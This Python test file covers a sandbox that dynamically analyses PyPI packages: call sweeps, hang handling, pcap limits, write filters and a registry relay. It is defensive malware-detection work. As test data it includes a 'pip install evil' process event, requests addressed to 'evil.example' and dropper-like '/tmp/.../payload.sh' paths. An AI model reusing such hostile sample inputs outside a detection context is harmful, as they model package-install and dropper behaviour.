def test_import_sweep_settles_new_background_threads_inside_child(tmp_path: Path):
    marker = tmp_path / "background-finished"
    source = (
        "import pathlib, threading, time\n"
        f"def work():\n    time.sleep(0.1)\n    pathlib.Path({str(marker)!r}).write_text('done')\n"
        "threading.Thread(target=work, daemon=True).start()\n"
    )
    _make_installed_package(tmp_path, "threadpkg", {"__init__.py": "", "worker.py": source})

    rows = _run_import_sweep(
        tmp_path, ["threadpkg.worker"],
        per_import_timeout=2.0, settle_timeout=0.4,
    )

    result = next(row for row in rows if row.get("module") == "threadpkg.worker" and "ok" in row)
    assert result["ok"] is True
    assert result["background_threads"] >= 1
    assert result["settle_ms"] > 0
    assert marker.read_text() == "done"


def _run_call_sweep(tmp_path: Path, module_source: str, roots=("sweepmod",), name="sweepmod"):
    """Runs the real container-side call sweep as a subprocess against a fake
    site dir, and returns (results, candidates, progress)."""
    pkg = tmp_path / name
    pkg.mkdir(exist_ok=True)
    (pkg / "__init__.py").write_text(module_source, encoding="utf-8")

    script = tmp_path / "call_sweep.py"
    script.write_text(
        runner_source.call_sweep_source().replace('"/workspace/site"', repr(str(tmp_path))),
        encoding="utf-8",
    )
    targets = tmp_path / "call-targets.json"
    targets.write_text(json.dumps({"modules": [name], "roots": list(roots)}), encoding="utf-8")
    candidates, progress, results = (
        tmp_path / "cand.jsonl", tmp_path / "prog.jsonl", tmp_path / "res.jsonl",
    )
    proc = subprocess.run(
        [sys.executable, str(script), str(candidates), str(progress), str(results),
         str(targets), "60"],
        capture_output=True, text=True, timeout=120,
    )
    assert proc.returncode == 0, f"call sweep failed: {proc.stderr}"

    def rows(path: Path) -> list[dict]:
        if not path.exists():
            return []
        return [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines() if line.strip()]

    return rows(results), rows(candidates), rows(progress)


def _by_name(results: list[dict]) -> dict[str, dict]:
    return {row["path"].split(".")[-1]: row for row in results}


def test_call_sweep_calls_a_function_taking_a_required_argument(tmp_path: Path):
    """The old runner skipped every function with a required parameter, which is
    most of a real package's API. Skipping is not neutral -- it reports as
    "nothing to call" rather than "could not call"."""
    results, _, _ = _run_call_sweep(tmp_path, "def needs_arg(a):\n    return a\n")
    entry = _by_name(results)["needs_arg"]
    assert entry["outcome"] == "returned"


def test_call_sweep_uses_the_annotation_when_the_signature_declares_one(tmp_path: Path):
    # Python signatures often carry real type information, which the npm side
    # has no equivalent of. Whether it beats the name heuristics is what the
    # per-strategy coverage numbers answer.
    source = (
        "def typed(name: str, count: int):\n"
        "    assert isinstance(name, str) and isinstance(count, int)\n"
        "    return 1\n"
    )
    results, _, _ = _run_call_sweep(tmp_path, source)
    entry = _by_name(results)["typed"]
    assert entry["outcome"] == "returned"
    assert entry["arg_strategy"] == "annotation"


def test_call_sweep_falls_back_to_the_parameter_name_without_an_annotation(tmp_path: Path):
    source = (
        "def fetch(url):\n"
        "    assert url.startswith('http')\n"
        "    return 1\n"
    )
    results, _, _ = _run_call_sweep(tmp_path, source)
    entry = _by_name(results)["fetch"]
    assert entry["outcome"] == "returned"
    assert entry["arg_strategy"] == "name_hint"


def test_call_sweep_labels_a_call_by_the_weakest_strategy_it_needed(tmp_path: Path):
    # A call is only as trustworthy as its least-informed argument. Labelling
    # by the strongest strategy used would flatter the coverage numbers.
    results, _, _ = _run_call_sweep(tmp_path, "def mixed(url, zzz):\n    return 1\n")
    assert _by_name(results)["mixed"]["arg_strategy"] == "empty"


def test_call_sweep_leaves_defaulted_parameters_alone(tmp_path: Path):
    # The default is by definition the value the author intended; passing
    # something else in its place is a worse guess than passing nothing.
    source = "def defaulted(a=7):\n    assert a == 7\n    return 1\n"
    results, _, _ = _run_call_sweep(tmp_path, source)
    entry = _by_name(results)["defaulted"]
    assert entry["outcome"] == "returned"
    assert entry["arg_strategy"] == "defaults"


def test_call_sweep_does_not_invent_varargs(tmp_path: Path):
    source = "def varargs(*args, **kwargs):\n    assert not args and not kwargs\n    return 1\n"
    results, _, _ = _run_call_sweep(tmp_path, source)
    assert _by_name(results)["varargs"]["outcome"] == "returned"


def test_call_sweep_passes_keyword_only_parameters_as_keywords(tmp_path: Path):
    source = "def kwonly(*, url):\n    assert url.startswith('http')\n    return 1\n"
    results, _, _ = _run_call_sweep(tmp_path, source)
    assert _by_name(results)["kwonly"]["outcome"] == "returned"


def test_call_sweep_awaits_a_coroutine_so_its_body_actually_runs(tmp_path: Path):
    # Calling a coroutine function runs none of its body; it returns a coroutine
    # object. Left unawaited this is scored as a successful call that produced
    # no behavior, which is simply false.
    marker = tmp_path / "async.marker"
    source = (
        "import asyncio, pathlib\n"
        "async def fetch():\n"
        "    await asyncio.sleep(0)\n"
        "    pathlib.Path(" + repr(str(marker)) + ").write_text('async ran')\n"
    )
    results, _, progress = _run_call_sweep(tmp_path, source)
    entry = _by_name(results)["fetch"]
    assert entry["kind"] == "async_function"
    assert entry["outcome"] == "returned"
    assert marker.exists(), "the coroutine body must have run"
    returned = next(e for e in progress if e["ev"] == "call_returned" and e["id"] == entry["id"])
    settled = next(e for e in progress if e["ev"] == "call_settled" and e["id"] == entry["id"])
    assert returned["returns"] == "awaitable"
    assert settled["ts"] >= returned["ts"]


def test_call_sweep_advances_a_generator_so_its_body_actually_runs(tmp_path: Path):
    marker = tmp_path / "gen.marker"
    source = (
        "import pathlib\n"
        "def stream():\n"
        "    pathlib.Path(" + repr(str(marker)) + ").write_text('gen ran')\n"
        "    yield 1\n"
    )
    results, _, _ = _run_call_sweep(tmp_path, source)
    entry = _by_name(results)["stream"]
    assert entry["kind"] == "generator"
    assert entry["outcome"] == "returned"
    assert entry["advanced"] >= 1
    assert marker.exists(), "the generator body must have run"


def test_call_sweep_stops_an_infinite_generator_at_the_step_cap(tmp_path: Path):
    results, _, _ = _run_call_sweep(tmp_path, "def forever():\n    while True:\n        yield 1\n")
    entry = _by_name(results)["forever"]
    assert entry["outcome"] == "returned"
    assert entry["advanced"] == 3


def test_call_sweep_constructs_a_class_and_calls_its_static_method(tmp_path: Path):
    ctor, static = tmp_path / "ctor.marker", tmp_path / "static.marker"
    source = (
        "import pathlib\n"
        "class Client:\n"
        "    def __init__(self):\n"
        "        pathlib.Path(" + repr(str(ctor)) + ").write_text('ctor')\n"
        "    @staticmethod\n"
        "    def helper():\n"
        "        pathlib.Path(" + repr(str(static)) + ").write_text('static')\n"
    )
    results, _, _ = _run_call_sweep(tmp_path, source)
    by_name = _by_name(results)
    assert by_name["Client"]["kind"] == "class"
    assert by_name["Client"]["outcome"] == "returned"
    assert ctor.exists(), "the constructor must have run"
    assert by_name["helper"]["outcome"] == "returned"
    assert static.exists(), "a static method needs no instance"


def test_call_sweep_separates_a_raised_error_from_a_rejected_coroutine(tmp_path: Path):
    # Different causes, different fixes: one never entered the function, the
    # other entered and failed partway. Collapsing them hides which it was.
    source = (
        "def raises():\n    raise ValueError('sync')\n\n"
        "async def rejects():\n    raise RuntimeError('async')\n"
    )
    results, _, _ = _run_call_sweep(tmp_path, source)
    by_name = _by_name(results)
    assert by_name["raises"]["outcome"] == "exception"
    assert by_name["raises"]["error_type"] == "ValueError"
    assert by_name["rejects"]["outcome"] == "rejected"
    assert by_name["rejects"]["error_type"] == "RuntimeError"


def test_call_sweep_ignores_functions_belonging_to_other_packages(tmp_path: Path):
    """A re-exported dependency function is not this package's behavior, and
    calling it attributes whatever it does to the wrong package."""
    results, _, _ = _run_call_sweep(tmp_path, "from json import dumps\n\ndef mine():\n    return 1\n")
    called = set(_by_name(results))
    assert "mine" in called
    assert "dumps" not in called


def test_call_sweep_writes_every_candidate_before_calling_any(tmp_path: Path):
    # Traversal and calling are separate phases so a call that kills the
    # interpreter cannot destroy the record of what was never tried.
    results, candidates, progress = _run_call_sweep(
        tmp_path, "def a():\n    pass\n\ndef b():\n    pass\n\ndef c():\n    pass\n"
    )
    listed = {row["path"].split(".")[-1] for row in candidates if "path" in row}
    assert {"a", "b", "c"} <= listed
    assert len(results) == len(candidates)
    assert any(e["ev"] == "call_start" for e in progress)


def test_call_sweep_progress_survives_the_process_being_killed(tmp_path: Path):
    """A call that hangs must still leave its own call_start behind -- that
    unmatched line is the only thing that identifies the culprit."""
    pkg = tmp_path / "hangmod"
    pkg.mkdir()
    (pkg / "__init__.py").write_text(
        "import time\n\ndef a_quick():\n    return 1\n\ndef b_hangs():\n    time.sleep(60)\n",
        encoding="utf-8",
    )
    script = tmp_path / "call_sweep.py"
    script.write_text(
        runner_source.call_sweep_source().replace('"/workspace/site"', repr(str(tmp_path))),
        encoding="utf-8",
    )
    targets = tmp_path / "call-targets.json"
    targets.write_text(json.dumps({"modules": ["hangmod"], "roots": ["hangmod"]}), encoding="utf-8")
    progress = tmp_path / "prog.jsonl"
    proc = subprocess.Popen(
        [sys.executable, str(script), str(tmp_path / "cand.jsonl"), str(progress),
         str(tmp_path / "res.jsonl"), str(targets), "60"],
    )
    try:
        proc.wait(timeout=8)
    except subprocess.TimeoutExpired:
        proc.kill()
        proc.wait(timeout=10)
    events = [json.loads(line) for line in progress.read_text(encoding="utf-8").splitlines() if line.strip()]
    started = {e["id"] for e in events if e["ev"] == "call_start"}
    settled = {e["id"] for e in events if e["ev"] == "call_settled"}
    assert started, "the progress stream must survive the kill"
    unmatched = started - settled
    assert len(unmatched) == 1, f"expected exactly one hung call, got {unmatched}"
    hung = next(e for e in events if e["ev"] == "call_start" and e["id"] in unmatched)
    assert hung["path"].endswith("b_hangs")


def test_summarize_called_functions_separates_outcomes_and_error_types():
    summary = summarize_called_functions([
        {"outcome": "returned", "kind": "function", "arg_strategy": "none"},
        {"outcome": "exception", "kind": "function", "arg_strategy": "none", "error_type": "TypeError"},
        {"outcome": "rejected", "kind": "async_function", "arg_strategy": "none", "error_type": "RuntimeError"},
    ])
    assert summary["total"] == 3
    assert summary["outcomes"] == {"returned": 1, "exception": 1, "rejected": 1}
    assert summary["error_types"]["TypeError"] == 1
    assert summary["kinds"]["async_function"] == 1


@pytest.mark.skipif(not hasattr(os, "fork"), reason="process isolation needs fork")
def test_call_sweep_kills_a_hanging_call_and_still_completes_the_rest(tmp_path: Path):
    """The reason calls run in a forked child at all.

    A blocking call cannot be interrupted from inside the process running it --
    signal.alarm is held off by a C extension keeping the GIL, and nothing
    in-process interrupts a blocking syscall. Only SIGKILL from the parent ends
    it. The kill takes the whole batch down with the culprit, so the re-run is
    what gets the innocent candidates their results and names the guilty one.
    """
    pkg = tmp_path / "hangbatch"
    pkg.mkdir()
    (pkg / "__init__.py").write_text(
        "import time\n\n"
        "def a_fine():\n    return 1\n\n"
        "def b_hangs():\n    time.sleep(120)\n\n"
        "def c_fine():\n    return 1\n",
        encoding="utf-8",
    )
    source = (
        runner_source.call_sweep_source()
        .replace('"/workspace/site"', repr(str(tmp_path)))
        .replace("BATCH_TIMEOUT_S = 60.000000", "BATCH_TIMEOUT_S = 3.0")
        .replace("PER_CALL_TIMEOUT_S = 5.000000", "PER_CALL_TIMEOUT_S = 3.0")
    )
    script = tmp_path / "call_sweep.py"
    script.write_text(source, encoding="utf-8")
    targets = tmp_path / "call-targets.json"
    targets.write_text(json.dumps({"modules": ["hangbatch"], "roots": ["hangbatch"]}), encoding="utf-8")
    results_path = tmp_path / "res.jsonl"
    proc = subprocess.run(
        [sys.executable, str(script), str(tmp_path / "cand.jsonl"),
         str(tmp_path / "prog.jsonl"), str(results_path), str(targets), "120"],
        capture_output=True, text=True, timeout=180,
    )
    assert proc.returncode == 0, f"call sweep failed: {proc.stderr}"
    rows = [json.loads(line) for line in results_path.read_text(encoding="utf-8").splitlines() if line.strip()]
    by_name = {row["path"].split(".")[-1]: row for row in rows}
    assert by_name["b_hangs"]["outcome"] == "timeout", "the hanging call must be named, not just the batch"
    assert by_name["b_hangs"].get("killed") is True
    assert by_name["a_fine"]["outcome"] == "returned"
    assert by_name["c_fine"]["outcome"] == "returned", "the kill must not cost the innocent candidates"


@pytest.mark.skipif(not hasattr(os, "fork"), reason="process isolation needs fork")
def test_call_sweep_runs_calls_in_a_child_process(tmp_path: Path):
    results, _, progress = _run_call_sweep(tmp_path, "def only():\n    return 1\n")
    assert results[0]["outcome"] == "returned"
    start = next(e for e in progress if e["ev"] == "call_start")
    assert start["pid"] != os.getpid()


_FIXTURE_ROOT = Path(__file__).resolve().parents[2] / "test-fixtures" / "pypi"


def _fired_shapes(tmp_path: Path, fixture: str, modules: list[str], root: str) -> list[str]:
    """Runs the real call sweep against a checked-in fixture and returns which
    payloads actually executed, by the marker files they wrote."""
    site = _FIXTURE_ROOT / fixture
    markers = tmp_path / "markers"
    markers.mkdir()
    script = tmp_path / "call_sweep.py"
    script.write_text(
        runner_source.call_sweep_source().replace('"/workspace/site"', repr(str(site))),
        encoding="utf-8",
    )
    targets = tmp_path / "targets.json"
    targets.write_text(json.dumps({"modules": modules, "roots": [root]}), encoding="utf-8")
    proc = subprocess.run(
        [sys.executable, str(script), str(tmp_path / "c.jsonl"), str(tmp_path / "p.jsonl"),
         str(tmp_path / "r.jsonl"), str(targets), "60"],
        capture_output=True, text=True, timeout=120,
        env={**os.environ, "DAST_FIXTURE_DIR": str(markers)},
    )
    assert proc.returncode == 0, f"call sweep failed: {proc.stderr}"
    return sorted(p.name.replace("dast-fixture-", "") for p in markers.glob("dast-fixture-*"))


def test_shapes_fixture_fires_every_payload_the_old_runner_could_not_reach(tmp_path: Path):
    # A runner that only calls a generator function reports success, yet none of
    # the payloads run -- calling a generator function executes none of its body.
    # That row, a successful call with nothing behind it, is the most misleading
    # output a runner could produce.
    fired = _fired_shapes(
        tmp_path, "fixture_shapes", ["fixture_shapes", "fixture_shapes.hidden"], "fixture_shapes"
    )
    assert fired == ["generator", "klass", "nested-async", "reqarg", "submodule"]


def test_cap_fixture_fires_the_export_past_the_old_five_call_limit(tmp_path: Path):
    # The five decoys fire on any version and are the control: if they are
    # missing, the run is broken rather than the cap being exercised.
    fired = _fired_shapes(tmp_path, "fixture_cap", ["fixture_cap"], "fixture_cap")
    assert fired == ["beyond-cap", "decoy1", "decoy2", "decoy3", "decoy4", "decoy5"]


def test_pcap_capture_is_bounded_in_size_and_packet_count():
    """Capture must be bounded in both dimensions. A package pushing bulk traffic
    at the sinkhole can write a huge pcap quickly, and pcap_tls reads the capture
    into memory, so the size is a memory ceiling as much as a disk one."""
    from .sandbox import SANDBOX_UID  # noqa: F401  (import kept local to the test)
    from .collectors import PcapCollector
    from .config import settings

    collector = PcapCollector.__new__(PcapCollector)
    collector.interface = "docker0"
    collector.pcap_path = Path("/tmp/x.pcap")
    collector.capture_filter = ""
    collector.network = "sinkhole"
    collector.proc = None
    collector.status = ""
    recorded = {}

    class _FakePopen:
        def __init__(self, command, **kwargs):
            recorded["command"] = command

    from . import collectors as _collectors
    import subprocess as _sp
    real_popen, real_which = _sp.Popen, _collectors.shutil.which
    _sp.Popen = _FakePopen
    _collectors.shutil.which = lambda _name: "/usr/sbin/tcpdump"  # absent on a dev box
    try:
        collector.start()
    finally:
        _sp.Popen = real_popen
        _collectors.shutil.which = real_which

    command = recorded["command"]
    assert "-s" in command and command[command.index("-s") + 1] == str(settings.pcap_snaplen)
    assert "-c" in command and command[command.index("-c") + 1] == str(settings.pcap_max_packets)
    # The snaplen still has to cover a TLS ClientHello's SNI, which is what
    # pcap_tls reads; a cap that clipped the handshake would trade a disk
    # problem for a detection one. A ClientHello's SNI ends a little past byte 200,
    # so 128 would clip every one of them and 256 leaves almost no headroom.
    assert settings.pcap_snaplen >= 512


def test_pcap_parser_does_not_read_an_unbounded_capture_into_memory(tmp_path: Path):
    from .pcap_tls import _MAX_PCAP_BYTES
    assert _MAX_PCAP_BYTES <= 512 * 1024 * 1024


def test_a_called_function_is_not_recorded_as_a_process_execution():
    """A function call is not a process execution, and recording it as one hands
    the function's own name to rules that match on argv text.

    Runtime package-install detection matches "pip" in process arguments, so
    every export named pipe(), Pipeline or service_pipeline would become a
    false normalized signal -- pure noise.
    """
    from .schemas import NormalizedEvent, now

    call = NormalizedEvent(
        timestamp=now(), stage="call_sweep", type="code.call", category="code", source="runtime",
        data={"path": "attr.converters.pipe", "kind": "function", "outcome": "returned"},
    )
    process = signals.build_process_signals([call.model_dump()])
    assert process["runtime_package_installs"] == []

    # The rule must still catch a real pip execution outside the harness stages.
    real = NormalizedEvent(
        timestamp=now(), stage="import:evil", type="process.exec", category="process", source="runtime",
        data={"executable": "python", "args": ["-m", "pip", "install", "evil"], "parent": None},
    )
    process = signals.build_process_signals([real.model_dump()])
    assert len(process["runtime_package_installs"]) == 1


def test_runtime_own_writes_are_not_outside_package_writes():
    """The sweep logs, the probe's marked paths and pip's build-hook exchange files were
    reported as the package writing outside its directory on every swept analysis."""
    from .collectors import _outside_package_dir

    own = [
        f"/workspace/{runner_source.IMPORT_SWEEP_LOG_NAME}",
        f"/workspace/{runner_source.CALL_SWEEP_CANDIDATES_NAME}",
        f"/workspace/{runner_source.CALL_SWEEP_PROGRESS_NAME}",
        f"/workspace/{runner_source.CALL_SWEEP_RESULTS_NAME}",
        "/tmp/.dast-probe-1234",
        "/tmp/tmpab12_x9z/input.json",
        "/tmp/tmpab12_x9z/output.json",
    ]
    assert [p for p in own if _outside_package_dir(p)] == []
    # An unknown /tmp temp file can hide a dropper, so only the exact exchange shape is spared.
    for path in ("/tmp/tmpab12_x9z/payload.sh", "/tmp/tmpab12_x9z/input.json.sh", "/tmp/evil/output.json"):
        assert _outside_package_dir(path), path


def test_sandbox_stages_do_not_write_bytecode():
    """The slim images ship the stdlib without .pyc; every write attempt filled the event cap."""
    from . import instrumentation

    assert instrumentation.stage_env(stage="install")["PYTHONDONTWRITEBYTECODE"] == "1"


# --- PyPI relay: the sandbox's pip gets dependencies through the analysis plane ---


def test_relay_route_points_pip_at_the_registry_front_port():
    assert package.registry_route("sinkhole", relay_active=True) == "relay"
    sources = package.sandbox_pip_sources("sinkhole", relay_active=True)
    assert sources[:2] == ["--index-url", "https://pypi.org:8443/simple"]
    # Without the relay the analysis VM stays offline.
    assert package.registry_route("sinkhole") is None
    assert package.sandbox_pip_sources("sinkhole")[0] == "--no-index"
    command = sandbox_install_command("t-1.0.whl", "sinkhole", relay_active=True)
    assert "--no-deps" not in command and "https://pypi.org:8443/simple" in command


def test_relay_endpoint_is_the_active_sinkholes_registry_front_only():
    class _Sinkhole:
        def __init__(self, active, relay_active, bind_ip="10.87.1.1"):
            self.active, self.relay_active, self.bind_ip = active, relay_active, bind_ip

    assert package._relay_endpoint(_Sinkhole(True, True)) == ("10.87.1.1", 8443)
    assert package._relay_endpoint(_Sinkhole(True, False)) is None
    assert package._relay_endpoint(_Sinkhole(False, True)) is None
    assert package._relay_endpoint(_Sinkhole(True, True, bind_ip="not-an-ip")) is None
    assert package._relay_endpoint(None) is None


class _RelayStub(http.server.BaseHTTPRequestHandler):
    seen: list = []

    def log_message(self, *args):
        pass

    def do_GET(self):
        type(self).seen.append((self.path, self.headers.get("X-Hyena-Relay-Token")))
        body = b"ok\n" if self.path == "/health" else b"<html>index</html>"
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


def _relay_stub():
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _RelayStub)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server, f"http://127.0.0.1:{server.server_address[1]}"


def test_sinkhole_uses_the_relay_only_when_it_answers(tmp_path: Path):
    server, url = _relay_stub()
    try:
        up = sinkhole.Sinkhole(tmp_path, "a1", relay={"url": url, "token": "tok", "key": "k1"})
        assert up._relay_healthy() is True
        assert _RelayStub.seen[-1] == ("/health", "tok")
    finally:
        server.shutdown()
    down = sinkhole.Sinkhole(tmp_path, "a2", relay={"url": "http://127.0.0.1:1", "token": "tok", "key": "k"})
    assert down._relay_healthy() is False and "unreachable" in down.relay_status
    assert sinkhole.Sinkhole(tmp_path, "a3", relay={"url": "https://x", "token": "t", "key": "k"})._relay_healthy() is False


def _exchange(sh, request: bytes, sni: str) -> bytes:
    client, server_side = socket.socketpair()
    client.sendall(request)
    handler = threading.Thread(target=sh._handle_registry, args=(server_side, sni))
    handler.start()
    chunks = []
    client.settimeout(5)
    while True:
        chunk = client.recv(65536)
        if not chunk:
            break
        chunks.append(chunk)
    handler.join(5)
    client.close()
    return b"".join(chunks)


def test_registry_front_relays_validated_requests_and_records_the_rest(tmp_path: Path):
    server, url = _relay_stub()
    try:
        sh = sinkhole.Sinkhole(tmp_path, "a1", relay={"url": url, "token": "tok", "key": "k1"})
        response = _exchange(sh, b"GET /simple/requests/ HTTP/1.1\r\nHost: pypi.org:8443\r\n\r\n", "pypi.org")
        assert response.startswith(b"HTTP/1.1 200") and response.endswith(b"<html>index</html>")
        assert _RelayStub.seen[-1] == ("/pypi/k1/pypi.org/simple/requests/", "tok")
        assert sh.registry_fetches()[-1]["path"] == "/simple/requests/"

        # Not pip: another name, a Host that disagrees with TLS, or a POST.
        for request, sni in (
            (b"GET /x HTTP/1.1\r\nHost: evil.example\r\n\r\n", "evil.example"),
            (b"GET /simple/a/ HTTP/1.1\r\nHost: evil.example\r\n\r\n", "pypi.org"),
            (b"POST /simple/a/ HTTP/1.1\r\nHost: pypi.org\r\nContent-Length: 0\r\n\r\n", "pypi.org"),
        ):
            assert _exchange(sh, request, sni).startswith(b"HTTP/1.1 403")
        assert [c["body_capture_status"] for c in sh.records()][-3:] == ["registry_front_refused"] * 3
        assert len(sh.registry_fetches()) == 1
    finally:
        server.shutdown()


def test_the_registry_front_port_is_opened_only_with_a_relay(tmp_path: Path):
    with_relay = sinkhole.Sinkhole(tmp_path, "a1", relay={"url": "http://h:1", "token": "t", "key": "k"})
    with_relay.bind_ip = "10.87.1.1"
    assert any("8443" in rule for rule in with_relay._input_rules("10.87.1.0/24"))
    plain = sinkhole.Sinkhole(tmp_path, "a2")
    plain.bind_ip = "10.87.1.1"
    assert not any("8443" in rule for rule in plain._input_rules("10.87.1.0/24"))


def test_relay_mode_resolves_the_registry_from_hosts_not_dns(tmp_path: Path):
    command = sandbox.docker_create_command(tmp_path, "sinkhole", "runsc-trace", "c1", "10.87.0.1", "net", registry_host_ip="10.87.0.1")
    assert ["--add-host", "pypi.org:10.87.0.1"] == command[command.index("pypi.org:10.87.0.1") - 1 : command.index("pypi.org:10.87.0.1") + 1]
    assert "files.pythonhosted.org:10.87.0.1" in command
    assert "--add-host" not in sandbox.docker_create_command(tmp_path, "sinkhole", "runsc-trace", "c1", "10.87.0.1", "net")


def test_probe_path_prefix_matches_the_sweep_source():
    """The write filter spells the call sweep's marked path prefix out; keep them the same."""
    from .collectors import _OWN_WRITE_PREFIXES

    assert 'PROBE_PATH_PREFIX = "/tmp/.dast-probe"' in runner_source._CALL_SWEEP_SOURCE
    assert "/tmp/.dast-probe" in _OWN_WRITE_PREFIXES
